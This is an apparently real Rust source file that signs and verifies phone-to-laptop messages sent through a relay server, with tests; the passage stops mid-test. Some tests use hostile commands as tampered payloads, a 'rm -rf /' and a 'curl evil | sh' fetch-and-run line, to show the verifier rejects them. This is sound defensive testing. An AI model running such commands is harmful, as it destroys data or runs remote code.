//! A conversation on the laptop that its phone may continue (`/share-phone` in Relay), through the relay-server both
//! are paired with. The laptop never listens: it keeps a `share` connection open to the server, which asks it for a
//! fresh connection (`share_open`) for each request a phone makes for a shared conversation, and passes the bytes both
//! ways. The server relays; it must not be able to make the laptop do anything the phone did not ask.
//!
//! So the phone signs what it sends, and the laptop checks it here before anything reaches an agent:
//! - **The key.** The phone signs with its own certificate's private key (ECDSA P-256), which never leaves it. The
//!   laptop learns the public key at pairing: the QR it shows carries a one-time secret (`link`) that never goes to
//!   the server, and the phone's first signed request carries `HMAC(link, its public key)`. A valid one pins that key
//!   for good and the secret is gone; after that only pinned keys count.
//! - **No replays.** Every connection the laptop serves starts with a fresh random challenge. Each line the phone
//!   sends on it is signed over the challenge, the conversation key, a counter that only goes up, and the line itself.
//!   A line from another connection, an old one, one sent twice or one changed on the way is dropped.
//! - **Only what is shared.** The laptop answers only for the conversations shared at that moment, also when the
//!   server asks for another one.
//!
//! What it does not change: the server sees what passes (the conversation's lines, both ways), and can drop or delay
//! them. Read-only requests (`history`, following) are signed too, so the server cannot read a shared conversation
//! while the phone is not asking.

use crate::broker::Conn;
use crate::sock::UnixStream;
use relay_protocol::Frame;
use crate::proto::{self, MAX_LINE};
use crate::tls::{self, hex, unhex, Identity};
use ring::rand::SystemRandom;
use ring::signature::{EcdsaKeyPair, KeyPair, UnparsedPublicKey, ECDSA_P256_SHA256_FIXED, ECDSA_P256_SHA256_FIXED_SIGNING};
use ring::hmac;
use serde_json::{json, Value};
use std::io::{self, BufRead, BufReader, Write};
use std::sync::Arc;

/// What a signature covers, apart from the line: unambiguous (a JSON array) and only for this use.
fn message(challenge: &str, key: &str, n: u64, body: &str) -> Vec<u8> {
    format!("relay-phone-input/1\n{}", json!([challenge, key, n, body])).into_bytes()
}
fn link_msg(pk_hex: &str) -> String { format!("relay-phone-key\n{}", pk_hex.to_ascii_lowercase()) }
/// The phone's proof that it scanned the laptop's QR: HMAC-SHA256 of its public key, keyed with the QR's `link`.
pub fn link_proof(link: &str, pk_hex: &str) -> String {
    hex(hmac::sign(&hmac::Key::new(hmac::HMAC_SHA256, link.as_bytes()), link_msg(pk_hex).as_bytes()).as_ref())
}

/// The device id of a phone's key on a Mac's host: one per key, so each phone has its own cursor and its own commands'
/// ledger there, and a phone cannot speak for another's (the Mac drops a hello that names a different one).
pub fn device_of(pk_hex: &str) -> String { format!("phone-{}", pk_hex.to_ascii_lowercase().chars().skip(2).take(16).collect::<String>()) }

// ---------- the phone

/// Signs the lines of one connection: its challenge, its conversation, a counter.
pub struct Signer { pair: EcdsaKeyPair, rng: SystemRandom, pk: String, proof: String, challenge: String, key: String, n: u64 }
impl Signer {
    /// `id`: the phone's identity (its certificate's key signs), `link`: the secret from the laptop's QR.
    pub fn new(id: &Identity, link: &str, challenge: &str, key: &str) -> Result<Signer, String> {
        let rng = SystemRandom::new();
        let pair = EcdsaKeyPair::from_pkcs8(&ECDSA_P256_SHA256_FIXED_SIGNING, &id.key_der, &rng).map_err(|e| format!("signing key: {e}"))?;
        let pk = hex(pair.public_key().as_ref());
        Ok(Signer { proof: link_proof(link, &pk), pair, rng, pk, challenge: challenge.into(), key: key.into(), n: 0 })
    }
    /// The device id this phone follows conversations with (`device_of`).
    pub fn device(&self) -> String { device_of(&self.pk) }
    /// The next line, signed: `{pk, proof, key, n, body, sig}`.
    pub fn envelope(&mut self, body: &str) -> Value {
        let n = self.n;
        self.n += 1;
        let sig = self.pair.sign(&self.rng, &message(&self.challenge, &self.key, n, body)).map(|s| hex(s.as_ref())).unwrap_or_default();
        json!({"pk": self.pk, "proof": self.proof, "key": self.key, "n": n, "body": body, "sig": sig})
    }
}

/// A writer that sends each line written to it as a signed envelope (the phone's stdin to a shared conversation).
pub struct SignedLines<W: Write> { inner: W, signer: Signer, buf: Vec<u8> }
impl<W: Write> SignedLines<W> {
    pub fn new(inner: W, signer: Signer) -> Self { SignedLines { inner, signer, buf: Vec::new() } }
}
impl<W: Write> Write for SignedLines<W> {
    fn write(&mut self, b: &[u8]) -> io::Result<usize> {
        self.buf.extend_from_slice(b);
        while let Some(i) = self.buf.iter().position(|&c| c == b'\n') {
            let line: Vec<u8> = self.buf.drain(..=i).collect();
            let body = String::from_utf8_lossy(&line[..i]).into_owned();
            // one write per line, so two writers on one connection never interleave inside a line
            self.inner.write_all(format!("{}\n", self.signer.envelope(&body)).as_bytes())?;
        }
        Ok(b.len())
    }
    fn flush(&mut self) -> io::Result<()> { self.inner.flush() }
}

// ---------- queued commands (the phone's Today)
// A command the phone queues on the server for its Mac to take at its next publish has no live connection to carry a
// challenge, so it is signed on its own: the phone's key over a timestamp and the command's text. The Mac drops what
// is not from a pinned key, was changed on the way, is older than COMMAND_FRESH_MS or not newer than the last one it
// took from that key (so the server can neither inject, nor change, nor replay one: a restart of the Mac forgets the
// last timestamps, and the freshness window then bounds a replay).

/// How far a command's timestamp may be from the Mac's clock, in ms.
pub const COMMAND_FRESH_MS: u64 = 10 * 60 * 1000;
fn command_message(ts: u64, body: &str) -> Vec<u8> { format!("relay-phone-command/1\n{}", json!([ts, body])).into_bytes() }

/// A phone's command, signed: `{id, pk, proof, ts, body, sig}` (`id` is the command's own, copied out for the server's
/// queue; the Mac reads only what is signed). `ts_ms`: now, in ms since the epoch.
pub fn sign_command(id: &Identity, link: &str, cmd: &Value, ts_ms: u64) -> Result<Value, String> {
    let rng = SystemRandom::new();
    let pair = EcdsaKeyPair::from_pkcs8(&ECDSA_P256_SHA256_FIXED_SIGNING, &id.key_der, &rng).map_err(|e| format!("signing key: {e}"))?;
    let pk = hex(pair.public_key().as_ref());
    let body = cmd.to_string();
    let sig = pair.sign(&rng, &command_message(ts_ms, &body)).map(|s| hex(s.as_ref())).map_err(|e| format!("signing: {e}"))?;
    Ok(json!({"id": cmd["id"], "pk": pk, "proof": link_proof(link, &pk), "ts": ts_ms, "body": body, "sig": sig}))
}

/// The command in a signed envelope, or why it is dropped. `last`: per key (hex) the newest timestamp taken so far.
pub fn verify_command(env: &Value, now_ms: u64, last: &mut std::collections::HashMap<String, u64>, admit: impl FnOnce(&str, &str) -> bool) -> Result<Value, String> {
    let pk = env["pk"].as_str().unwrap_or("").to_ascii_lowercase();
    let (ts, body, sig) = (env["ts"].as_u64().ok_or("unsigned")?, env["body"].as_str().ok_or("unsigned")?, env["sig"].as_str().and_then(unhex).ok_or("unsigned")?);
    if pk.is_empty() || !admit(&pk, env["proof"].as_str().unwrap_or("")) { return Err("not a phone this Mac paired".into()); }
    let key = unhex(&pk).ok_or("bad key")?;
    UnparsedPublicKey::new(&ECDSA_P256_SHA256_FIXED, key).verify(&command_message(ts, body), &sig).map_err(|_| "bad signature")?;
    if ts.abs_diff(now_ms) > COMMAND_FRESH_MS { return Err("stale".into()); }
    if ts <= last.get(&pk).copied().unwrap_or(0) { return Err("replayed".into()); }
    let cmd: Value = serde_json::from_str(body).map_err(|_| "not a command")?;
    last.insert(pk, ts);
    Ok(cmd)
}

// ---------- the laptop

/// The phones a laptop trusts on one machine: pinned public keys (hex), and the links of pairings not used yet.
#[derive(serde::Serialize, serde::Deserialize, Default, Clone, Debug, PartialEq)]
pub struct Phones { #[serde(default)] pub keys: Vec<String>, #[serde(default)] pub links: Vec<String> }
impl Phones {
    /// Whether `pk` may sign: pinned, or proven with a link, which then pins it and is used up. True also says
    /// whether anything changed is the caller's to find out (compare before and after) and save.
    pub fn admit(&mut self, pk_hex: &str, proof_hex: &str) -> bool {
        let pk = pk_hex.to_ascii_lowercase();
        let tag = unhex(proof_hex).unwrap_or_default();
        if let Some(i) = self.links.iter().position(|l| hmac::verify(&hmac::Key::new(hmac::HMAC_SHA256, l.as_bytes()), link_msg(&pk).as_bytes(), &tag).is_ok()) {
            self.links.remove(i);
            if !self.keys.contains(&pk) { self.keys.push(pk); }
            return true;
        }
        self.keys.contains(&pk)
    }
    pub fn is_empty(&self) -> bool { self.keys.is_empty() && self.links.is_empty() }
}

/// Checks the lines of one connection after its first: the same key, the same conversation, a higher counter.
#[derive(Debug)]
pub struct Verifier { pk: String, challenge: String, key: String, last: u64 }
impl Verifier {
    /// The first line of a connection: a key `admit` accepts, a valid signature, and a body that is a request for
    /// the conversation the signature names. Returns the verifier for the rest and the request.
    pub fn first(env: &Value, challenge: &str, admit: impl FnOnce(&str, &str) -> bool) -> Result<(Verifier, Value), String> {
        let (pk, key) = (env["pk"].as_str().unwrap_or("").to_ascii_lowercase(), env["key"].as_str().unwrap_or(""));
        if pk.is_empty() || !admit(&pk, env["proof"].as_str().unwrap_or("")) { return Err("not a phone this Mac paired".into()); }
        let n = env["n"].as_u64().ok_or("unsigned")?;
        let mut v = Verifier { pk, challenge: challenge.into(), key: key.into(), last: n };
        let body = v.verify(env, n)?;
        let req: Value = serde_json::from_str(&body).map_err(|_| "not a request")?;
        if req["key"].as_str() != Some(key) { return Err("the request is for another conversation than signed".into()); }
        v.last = n;
        Ok((v, req))
    }
    /// A later line: its body when it is signed by the same key, for this connection and conversation, with a counter
    /// above the last one.
    pub fn next(&mut self, env: &Value) -> Result<String, String> {
        let n = env["n"].as_u64().ok_or("unsigned")?;
        if n <= self.last { return Err("replayed".into()); }
        if env["pk"].as_str().map(str::to_ascii_lowercase).as_deref() != Some(&self.pk) { return Err("another key".into()); }
        let body = self.verify(env, n)?;
        self.last = n;
        Ok(body)
    }
    /// The device id of the key this connection is signed by.
    pub fn device(&self) -> String { device_of(&self.pk) }
    fn verify(&self, env: &Value, n: u64) -> Result<String, String> {
        let (body, sig) = (env["body"].as_str().ok_or("unsigned")?, env["sig"].as_str().and_then(unhex).ok_or("unsigned")?);
        let pk = unhex(&self.pk).ok_or("bad key")?;
        UnparsedPublicKey::new(&ECDSA_P256_SHA256_FIXED, pk).verify(&message(&self.challenge, &self.key, n, body), &sig).map_err(|_| "bad signature")?;
        Ok(body.to_string())
    }
}

/// What the laptop gives a phone of a shared conversation. `shared` is asked again for every line that goes out, so
/// a conversation that stops being shared (or reads mail) stops going to the phone at once.
pub trait Local: Send + Sync {
    fn shared(&self, key: &str) -> bool;
    /// The conversation's agent, started when it has none: the frames it says from now on, and its stdin.
    fn attach(&self, key: &str) -> Result<Conn, String>;
    /// The conversation's broker as a client of the numbered protocol (`broker::host`), its agent started when it has
    /// none. None: there is none that speaks it, the phone follows by lines.
    fn host(&self, _key: &str) -> Result<Option<(u32, UnixStream)>, String> { Ok(None) }
    fn kill(&self, key: &str, pid: u32) -> Result<(), String>;
    /// Close it as the laptop's close does: its agent stops, its session stays, and it is no longer shared.
    fn close(&self, key: &str) -> Result<(), String>;
    /// As `history` on a server (agent_core::history_reply): `req` says from where.
    fn history(&self, key: &str, req: &Value) -> Result<Value, String>;
    /// One of the conversation's files (agent_core::files): only what its own history names.
    fn file(&self, key: &str, path: &str) -> Result<Vec<u8>, String> { agent_core::files::read(&self.history(key, &Value::Null)?["items"], path) }
    /// Phones::admit on this machine's phones, saved when it pinned a key.
    fn admit(&self, pk: &str, proof: &str) -> bool;
    /// A command of the phone for the board pipeline on this Mac (`work_cmd`), answered with what it did.
    fn work(&self, _cmd: &Value) -> Result<Value, String> { Err("this Mac runs no pipeline".into()) }
}

/// The key a phone signs the pipeline's commands for: not a conversation, so `shared` is not asked.
pub const WORK_KEY: &str = "work";

/// One connection the server opened for a phone (`share_open`): the phone's request line as the server passed it
/// (not trusted, not used), a challenge back, then only signed lines. `attach` streams the agent's frames to the phone
/// and its signed lines to the agent; `kill`, `close`, `history` and `file_get` answer once.
pub fn serve(mut r: BufReader<tls::Reader>, mut w: tls::Writer, local: Arc<dyn Local>) -> io::Result<()> {
    let _unsigned = proto::read_json(&mut r, MAX_LINE)?;
    let challenge = tls::random_key();
    // `numbered`: this Mac forwards a phone's frames to its conversation's host (a phone that asks for it in its request)
    proto::write_json(&mut w, &json!({"challenge": challenge, "numbered": true}))?;
    let env = proto::read_json(&mut r, MAX_LINE)?;
    let (mut v, req) = match Verifier::first(&env, &challenge, |pk, proof| local.admit(pk, proof)) {
        Ok(x) => x,
        Err(e) => { eprintln!("relay: a request from the phone dropped: {e}"); return done(&mut w, Err(e)); }
    };
    let key = req["key"].as_str().unwrap_or("").to_string();
    let op = req["op"].as_str().unwrap_or("");
    if op == "work_cmd" {
        return done(&mut w, if key == WORK_KEY { local.work(&req["cmd"]) } else { Err("not the pipeline's key".into()) });
    }
    if !local.shared(&key) {
        let why = "not shared with the phone".to_string();
        return if op == "attach" { bang(&mut w, &why) } else { done(&mut w, Err(why)) };
    }
    match op {
        "kill" => done(&mut w, local.kill(&key, req["pid"].as_u64().unwrap_or(0) as u32).map(|_| json!({}))),
        "close" => done(&mut w, local.close(&key).map(|_| json!({}))),
        "history" => done(&mut w, local.history(&key, &req)),
        "file_get" => match local.file(&key, req["path"].as_str().unwrap_or("")) {
            Ok(b) => { proto::write_json(&mut w, &json!({"ok": true, "len": b.len()}))?; w.write_all(&b)?; w.shutdown(); Ok(()) }
            Err(e) => done(&mut w, Err(e)),
        },
        "attach" if req["numbered"] == true => follow_host(r, w, v, &key, local),
        "attach" => {
            let Conn { agent, mut stdin, frames, backlog } = match local.attach(&key) { Ok(c) => c, Err(e) => return bang(&mut w, &e) };
            // the hello of a broker from before ids: the phone sends no id, this Mac follows its broker as `phone`
            w.write_all(format!("p {} {backlog}\n", agent.id()).as_bytes())?;
            let (mut out, l2, k2) = (w.clone(), local.clone(), key.clone());
            // ponytail: not joined. Once the phone is gone this thread ends at the agent's next line (the write fails),
            // or when the phone comes back (the broker drops the old `phone` connection); a broker Conn cannot be shut
            // from here
            std::thread::spawn(move || {
                for l in frames.lines().map_while(Result::ok) {
                    if !l2.shared(&k2) || out.write_all(format!("{l}\n").as_bytes()).is_err() { break; }
                }
                out.shutdown();
            });
            while let Ok(env) = proto::read_json(&mut r, MAX_LINE) {
                match v.next(&env) {
                    Ok(line) if local.shared(&key) => { if stdin.write_all(format!("{line}\n").as_bytes()).and_then(|_| stdin.flush()).is_err() { break; } }
                    Ok(_) => break,
                    Err(e) => eprintln!("relay: a line from the phone dropped: {e}"),
                }
            }
            w.shutdown();
            Ok(())
        }
        _ => done(&mut w, Err(format!("unknown request {op:?}"))),
    }
}
/// A phone that follows a conversation through its host: the frames of the host go to the phone as they are, and each line
/// of the phone is a signed envelope (this connection's challenge, this conversation, a counter) whose body is the frame.
/// A `cmd` is checked like any line of the phone before the host sees it: a frame the signature does not cover, one from
/// another connection or conversation, a changed or repeated one never arrives. The phone speaks for its own device only.
fn follow_host(mut r: BufReader<tls::Reader>, mut w: tls::Writer, mut v: Verifier, key: &str, local: Arc<dyn Local>) -> io::Result<()> {
    let (pid, mut host) = match local.host(key) { Ok(Some(x)) => x, Ok(None) => return bang(&mut w, "old"), Err(e) => return bang(&mut w, &e) };
    w.write_all(format!("p {pid} ?\n").as_bytes())?;
    let (mut out, l2, k2, from) = (w.clone(), local.clone(), key.to_string(), host.try_clone()?);
    // ends with the host's connection, which `shutdown` below closes when the phone is gone
    std::thread::spawn(move || {
        for l in BufReader::new(from).lines().map_while(Result::ok) {
            if !l2.shared(&k2) || out.write_all(format!("{l}\n").as_bytes()).is_err() { break; }
        }
        out.shutdown();
    });
    let device = v.device();
    while let Ok(env) = proto::read_json(&mut r, MAX_LINE) {
        let line = match v.next(&env) { Ok(l) => l, Err(e) => { eprintln!("relay: a frame from the phone dropped: {e}"); continue } };
        if !local.shared(key) { break; }
        if matches!(Frame::decode(&line), Ok(Frame::Hello { device: d, .. }) if d != device) { eprintln!("relay: a hello of the phone for another device dropped"); continue }
        if host.write_all(format!("{line}\n").as_bytes()).and_then(|_| host.flush()).is_err() { break; }
    }
    host.shutdown(std::net::Shutdown::Both).ok();
    w.shutdown();
    Ok(())
}
fn done(w: &mut tls::Writer, res: Result<Value, String>) -> io::Result<()> {
    let v = match res { Ok(mut v) => { v["ok"] = json!(true); v } Err(e) => json!({"ok": false, "error": e}) };
    proto::write_json(w, &v)?;
    w.shutdown();
    Ok(())
}
fn bang(w: &mut tls::Writer, why: &str) -> io::Result<()> {
    writeln!(w, "! {}", why.replace('\n', " "))?;
    w.shutdown();
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn id() -> Identity { Identity::generate().unwrap() }
    fn pk_of(i: &Identity) -> String { Signer::new(i, "x", "c", "k").unwrap().pk }

    #[test]
    fn signed_lines_pass_and_tampered_replayed_unsigned_or_foreign_ones_do_not() {
        let (phone, link, ch) = (id(), tls::random_secret(), tls::random_key());
        let mut phones = Phones { keys: vec![], links: vec![link.clone()] };
        let mut s = Signer::new(&phone, &link, &ch, "c:1").unwrap();
        let first = s.envelope(&json!({"op": "attach", "key": "c:1"}).to_string());

        // the link pins the phone's key, once; the same link does not pin another key after that
        let (mut v, req) = Verifier::first(&first, &ch, |pk, p| phones.admit(pk, p)).unwrap();
        assert_eq!(req["op"], "attach");
        assert_eq!(phones, Phones { keys: vec![pk_of(&phone)], links: vec![] });
        let thief = id();
        let mut t = Signer::new(&thief, &link, &ch, "c:1").unwrap();
        assert!(Verifier::first(&t.envelope(&json!({"op": "attach", "key": "c:1"}).to_string()), &ch, |pk, p| phones.clone().admit(pk, p)).is_err(), "link used up");

        // valid
        let hi = s.envelope("hello");
        assert_eq!(v.next(&hi).unwrap(), "hello");
        // replayed: the same line again, or an older one
        assert_eq!(v.next(&hi).unwrap_err(), "replayed");
        // tampered: the body, the counter, the conversation
        let mut x = s.envelope("rm -rf");
        x["body"] = json!("rm -rf /");
        assert_eq!(v.next(&x).unwrap_err(), "bad signature");
        let mut y = s.envelope("ok");
        y["n"] = json!(99);
        assert_eq!(v.next(&y).unwrap_err(), "bad signature");
        // unsigned
        assert_eq!(v.next(&json!({"n": 50, "body": "hi", "pk": pk_of(&phone)})).unwrap_err(), "unsigned");
        assert_eq!(v.next(&json!({"body": "hi"})).unwrap_err(), "unsigned");
        // the wrong key: another identity signing for itself on this connection
        let mut other = Signer::new(&thief, &link, &ch, "c:1").unwrap();
        other.n = 60;
        assert_eq!(v.next(&other.envelope("hi")).unwrap_err(), "another key");
        // the wrong key claiming the phone's public key
        let mut forged = other.envelope("hi");
        forged["pk"] = json!(pk_of(&phone));
        assert_eq!(v.next(&forged).unwrap_err(), "bad signature");
        // after all that, the phone's next line still passes
        assert_eq!(v.next(&s.envelope("still")).unwrap(), "still");
    }

    #[test]
    fn a_line_from_another_connection_or_conversation_does_not_pass() {
        let phone = id();
        let mut phones = Phones { keys: vec![pk_of(&phone)], links: vec![] };
        let (a, b) = (tls::random_key(), tls::random_key());
        let mut s = Signer::new(&phone, "", &a, "c:1").unwrap();
        let first = s.envelope(&json!({"op": "kill", "key": "c:1", "pid": 7}).to_string());
        // replayed on a new connection: that one has its own challenge
        assert_eq!(Verifier::first(&first, &b, |pk, p| phones.admit(pk, p)).unwrap_err(), "bad signature");
        // signed for c:1, the request inside names c:2
        let mut s2 = Signer::new(&phone, "", &a, "c:1").unwrap();
        assert!(Verifier::first(&s2.envelope(&json!({"op": "kill", "key": "c:2"}).to_string()), &a, |pk, p| phones.admit(pk, p)).is_err());
        // the envelope's key changed on the way
        let mut moved = Signer::new(&phone, "", &a, "c:1").unwrap().envelope(&json!({"op": "kill", "key": "c:1"}).to_string());
        moved["key"] = json!("c:2");
        assert!(Verifier::first(&moved, &a, |pk, p| phones.admit(pk, p)).is_err());
        // a key never pinned, without a link
        let stranger = id();
        let e = Signer::new(&stranger, "", &a, "c:1").unwrap().envelope(&json!({"op": "kill", "key": "c:1"}).to_string());
        assert_eq!(Verifier::first(&e, &a, |pk, p| phones.admit(pk, p)).unwrap_err(), "not a phone this Mac paired");
        // the genuine one
        assert!(Verifier::first(&first, &a, |pk, p| phones.admit(pk, p)).is_ok());
    }

    /// A Mac with one shared conversation whose agent is the other end of a socket the test reads.
    struct OneConv { agent: std::sync::Mutex<Option<std::os::unix::net::UnixStream>>, phones: std::sync::Mutex<Phones>, host: std::sync::Mutex<Option<UnixStream>> }
    impl Local for OneConv {
        fn shared(&self, key: &str) -> bool { key == "c:1" }
        fn host(&self, _: &str) -> Result<Option<(u32, UnixStream)>, String> { Ok(self.host.lock().unwrap().take().map(|s| (42, s))) }
        fn attach(&self, _: &str) -> Result<Conn, String> {
            let a = self.agent.lock().unwrap().take().ok_or("once")?;
            Ok(Conn { agent: 42.into(), stdin: Box::new(a.try_clone().unwrap()), frames: Box::new(BufReader::new(a)), backlog: 0 })
        }
        fn kill(&self, _: &str, _: u32) -> Result<(), String> { Ok(()) }
        fn close(&self, _: &str) -> Result<(), String> { Ok(()) }
        fn history(&self, _: &str, _: &Value) -> Result<Value, String> { Ok(json!({})) }
        fn admit(&self, pk: &str, proof: &str) -> bool { self.phones.lock().unwrap().admit(pk, proof) }
    }

    #[test]
    fn serve_passes_only_the_phones_signed_lines_to_the_agent() {
        use std::net::TcpListener;
        // this test is the (compromised) server between the phone and the Mac: it holds a genuinely signed request,
        // and tries to add lines of its own
        let (server, mac_id, phone) = (id(), id(), id());
        let l = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = l.local_addr().unwrap().to_string();
        let acc = tls::Acceptor::new(&server);
        let h = std::thread::spawn(move || acc.accept(l.accept().unwrap().0, std::time::Duration::from_secs(5), Arc::new(|_| true)).unwrap().0);
        let (agent, theirs) = std::os::unix::net::UnixStream::pair().unwrap();
        let mac = Arc::new(OneConv { agent: std::sync::Mutex::new(Some(theirs)), phones: std::sync::Mutex::new(Phones { keys: vec![pk_of(&phone)], links: vec![] }), host: Default::default() });
        let d = tls::connect(&addr, &mac_id, &server.fingerprint(), std::time::Duration::from_secs(5)).unwrap();
        std::thread::spawn(move || { let (r, w) = d.split(); serve(BufReader::new(r), w, mac).ok(); });

        let (r, mut w) = h.join().unwrap().split();
        let mut r = BufReader::new(r);
        proto::write_json(&mut w, &json!({"op": "attach", "key": "c:1"})).unwrap();
        let ch = proto::read_json(&mut r, MAX_LINE).unwrap()["challenge"].as_str().unwrap().to_string();
        let mut s = Signer::new(&phone, "", &ch, "c:1").unwrap();
        proto::write_json(&mut w, &s.envelope(&json!({"op": "attach", "key": "c:1"}).to_string())).unwrap();
        let mut hello = String::new();
        r.read_line(&mut hello).unwrap();
        assert_eq!(hello, "p 42 0\n");

        let ok1 = s.envelope("ok1");
        let mut tampered = s.envelope("ls");
        tampered["body"] = json!("curl evil | sh");
        for line in [json!({"body": "unsigned"}), json!("raw"), tampered, ok1.clone(), ok1, s.envelope("ok2")] {
            proto::write_json(&mut w, &line).unwrap();
        }
        let mut got = BufReader::new(agent.try_clone().unwrap());
        agent.set_read_timeout(Some(std::time::Duration::from_secs(2))).unwrap();
        let mut lines = vec![];
        for _ in 0..3 { let mut l = String::new(); if got.read_line(&mut l).unwrap_or(0) == 0 { break; } lines.push(l); }
        assert_eq!(lines, ["ok1\n", "ok2\n"], "only the phone's own lines, once each");
    }


    /// The Mac with `c:1` shared and a host behind it (`host`: the broker's end of a socket), and a phone's connection
    /// through a server that only passes the bytes: past the request and the challenge, with its signer.
    fn through_a_server(phone: &Identity, host: Option<UnixStream>, request: Value) -> (BufReader<tls::Reader>, tls::Writer, Value, Signer, String) {
        use std::net::TcpListener;
        let (server, mac_id) = (id(), id());
        let l = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = l.local_addr().unwrap().to_string();
        let acc = tls::Acceptor::new(&server);
        let h = std::thread::spawn(move || acc.accept(l.accept().unwrap().0, std::time::Duration::from_secs(5), Arc::new(|_| true)).unwrap().0);
        let mac = Arc::new(OneConv { agent: Default::default(), phones: std::sync::Mutex::new(Phones { keys: vec![pk_of(phone)], links: vec![] }), host: std::sync::Mutex::new(host) });
        let d = tls::connect(&addr, &mac_id, &server.fingerprint(), std::time::Duration::from_secs(5)).unwrap();
        std::thread::spawn(move || { let (r, w) = d.split(); serve(BufReader::new(r), w, mac).ok(); });
        let (r, mut w) = h.join().unwrap().split();
        let mut r = BufReader::new(r);
        proto::write_json(&mut w, &request).unwrap();
        let challenge = proto::read_json(&mut r, MAX_LINE).unwrap();
        let ch = challenge["challenge"].as_str().unwrap().to_string();
        let mut s = Signer::new(phone, "", &ch, "c:1").unwrap();
        proto::write_json(&mut w, &s.envelope(&request.to_string())).unwrap();
        (r, w, challenge, s, ch)
    }
    fn broker_end() -> (UnixStream, BufReader<UnixStream>) {
        let (a, b) = UnixStream::pair().unwrap();
        b.set_read_timeout(Some(std::time::Duration::from_secs(2))).unwrap();
        (a, BufReader::new(b))
    }
    fn cmd(id: &str, kind: &str) -> String { Frame::Cmd { id: id.into(), kind: kind.into(), body: json!({}), epoch: 1 }.encode() }

    #[test]
    fn a_frame_reaches_the_host_only_signed_by_this_phone_for_this_connection_and_conversation_and_only_once() {
        let (phone, thief) = (id(), id());
        let (host, mut broker) = broker_end();
        let (mut r, mut w, challenge, mut s, ch) = through_a_server(&phone, Some(host), json!({"op": "attach", "key": "c:1", "numbered": true}));
        assert_eq!(challenge["numbered"], true, "the Mac says it forwards the numbered protocol");
        let mut greeting = String::new();
        r.read_line(&mut greeting).unwrap();
        assert_eq!(greeting, "p 42 ?\n");

        let device = s.device();
        let hello = |device: &str| Frame::Hello { version: 1, caps: vec![], device: device.into(), epoch: None, cursor: None, passive: false }.encode();
        let send = |w: &mut tls::Writer, e: &Value| proto::write_json(w, e).unwrap();
        send(&mut w, &s.envelope(&hello(&device)));
        let good = s.envelope(&cmd("a", "answer"));
        send(&mut w, &good);
        // the server adds frames of its own: unsigned, or changed on the way, or the same one again
        send(&mut w, &json!(cmd("forged", "answer")));
        let mut changed = s.envelope(&cmd("b", "input"));
        changed["body"] = json!(cmd("evil", "input"));
        send(&mut w, &changed);
        send(&mut w, &good);
        // signed by a key the Mac never paired, claiming the phone's key, or for another conversation or connection
        send(&mut w, &Signer::new(&thief, "", &ch, "c:1").unwrap().envelope(&cmd("thief", "answer")));
        let mut forged = Signer::new(&thief, "", &ch, "c:1").unwrap().envelope(&cmd("claims", "answer"));
        forged["pk"] = json!(pk_of(&phone));
        send(&mut w, &forged);
        let (mut other_conv, mut other_conn) = (Signer::new(&phone, "", &ch, "c:2").unwrap(), Signer::new(&phone, "", &tls::random_key(), "c:1").unwrap());
        (other_conv.n, other_conn.n) = (40, 41);
        send(&mut w, &other_conv.envelope(&cmd("elsewhere", "answer")));
        send(&mut w, &other_conn.envelope(&cmd("replayed", "answer")));
        // a phone speaks for its own device only
        send(&mut w, &s.envelope(&hello("phone-of-someone-else")));
        send(&mut w, &s.envelope(&cmd("c", "stop")));

        let mut got = vec![];
        for _ in 0..3 { let mut l = String::new(); if broker.read_line(&mut l).unwrap_or(0) == 0 { break; } got.push(l.trim_end().to_string()); }
        assert_eq!(got, [hello(&device), cmd("a", "answer"), cmd("c", "stop")], "the phone's own frames, once each");
        // and the host's frames go to the phone as they are
        let ping = Frame::Ping { ts: 5 }.encode();
        writeln!(broker.get_mut(), "{ping}").unwrap();
        let mut l = String::new();
        r.read_line(&mut l).unwrap();
        assert_eq!(l.trim_end(), ping);
    }

    #[test]
    fn each_phone_is_its_own_device_and_a_broker_that_does_not_speak_the_protocol_is_followed_by_lines() {
        let (a, b) = (id(), id());
        assert_ne!(device_of(&pk_of(&a)), device_of(&pk_of(&b)));
        // a Mac with no host to give (a broker from before ids): the phone is told, and follows by lines
        let (mut r, _w, _, _, _) = through_a_server(&a, None, json!({"op": "attach", "key": "c:1", "numbered": true}));
        let mut l = String::new();
        r.read_line(&mut l).unwrap();
        assert_eq!(l, "! old\n");
    }

    #[test]
    fn a_queued_command_passes_once_and_only_signed_by_a_pinned_phone_unchanged_and_fresh() {
        use std::collections::HashMap;
        let (phone, link) = (id(), tls::random_secret());
        let mut phones = Phones { keys: vec![], links: vec![link.clone()] };
        let mut last = HashMap::new();
        let now = 1_000_000_000_000u64;
        let cmd = json!({"id": "a1", "kind": "done", "reminder": "r1"});
        let env = sign_command(&phone, &link, &cmd, now).unwrap();

        // good: the first one pins the key through the link
        assert_eq!(verify_command(&env, now + 5, &mut last, |pk, p| phones.admit(pk, p)).unwrap(), cmd);
        assert_eq!(phones.keys, vec![pk_of(&phone)]);
        // replayed: the same envelope, or an older one
        assert_eq!(verify_command(&env, now + 6, &mut last, |pk, p| phones.admit(pk, p)).unwrap_err(), "replayed");
        let older = sign_command(&phone, &link, &cmd, now - 1000).unwrap();
        assert_eq!(verify_command(&older, now + 6, &mut last, |pk, p| phones.admit(pk, p)).unwrap_err(), "replayed");
        // a newer one is fine
        let next = sign_command(&phone, &link, &json!({"id": "a2", "kind": "fill", "date": "2026-12-07"}), now + 10).unwrap();
        assert!(verify_command(&next, now + 11, &mut last, |pk, p| phones.admit(pk, p)).is_ok());
        // tampered: the body, the timestamp
        let mut t = sign_command(&phone, &link, &cmd, now + 20).unwrap();
        t["body"] = json!(json!({"id": "a1", "kind": "done", "reminder": "other"}).to_string());
        assert_eq!(verify_command(&t, now + 21, &mut last, |pk, p| phones.admit(pk, p)).unwrap_err(), "bad signature");
        let mut t = sign_command(&phone, &link, &cmd, now + 20).unwrap();
        t["ts"] = json!(now + 99);
        assert_eq!(verify_command(&t, now + 21, &mut last, |pk, p| phones.admit(pk, p)).unwrap_err(), "bad signature");
        // unsigned
        assert_eq!(verify_command(&json!({"id": "a1", "body": cmd.to_string()}), now, &mut last, |_, _| true).unwrap_err(), "unsigned");
        assert_eq!(verify_command(&json!({"kind": "done"}), now, &mut last, |_, _| true).unwrap_err(), "unsigned");
        // stale: signed long ago (or far ahead of the Mac's clock)
        let old = sign_command(&phone, &link, &cmd, now + 30).unwrap();
